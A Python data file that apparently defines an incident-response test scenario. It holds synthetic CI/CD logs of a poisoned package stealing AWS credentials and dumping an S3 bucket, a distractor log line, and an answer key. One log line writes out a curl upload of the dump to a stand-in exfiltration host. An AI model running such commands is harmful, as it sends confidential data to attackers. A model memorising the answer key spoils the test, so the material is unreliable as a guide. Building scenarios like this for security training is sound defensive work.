"""Scenario 3: Supply Chain Dependency Poisoning -> Internal Token Theft -> S3 Dump (FR-33)."""

SCENARIO_3_DATA = {
    "title": "Scenario 3: CI/CD Supply Chain Compromise and Cloud Token Exfiltration",
    "description": "A compromised third-party npm/pypi package pulled during automated deployment harvests ambient cloud environment variables and uses an AWS IAM role token to dump sensitive buckets.",
    "raw_logs": """# CI/CD Build Host
2026-11-10T06:12:00Z build-runner git_pull repository_update SUCCESS
2026-11-10T06:12:45Z build-runner npm_install dependency_poisoned_analytics_v2.1 SUCCESS
2026-11-10T06:13:30Z build-runner nodejs env_harvest_AWS_SECRET_ACCESS_KEY SUCCESS
# Token Usage
2026-11-10T06:18:15Z payment-service 192.0.2.14 aws_sts_assume_role_with_stolen_token SUCCESS
2026-11-10T06:21:40Z payment-service 192.0.2.14 aws_s3_sync s3://corporate-confidential-bucket /tmp/dump SUCCESS
2026-11-10T06:25:05Z payment-service 192.0.2.14 curl -T /tmp/dump https://dark-storage-exfil.org/upload SUCCESS
""",
    "contradiction_log_line": """2026-11-10T06:13:25Z build-runner devops_engineer approved_secret_rotation_cronjob: scheduled_job ticket#9011 SUCCESS
""",
    "answer_key": {
        "ingress_vector": "Malicious package 'dependency_poisoned_analytics_v2.1' in CI/CD pipeline",
        "privilege_escalation": "Environment variable credential harvesting (AWS STS token)",
        "lateral_pivot": "Internal cloud IAM role assume",
        "impact": "S3 bucket sync and remote data upload",
        "mitre_techniques": ["T1195", "T1003", "T1530", "T1048"],
        "critical_entities": ["build-runner", "payment-service", "dark-storage-exfil.org"]
    }
}

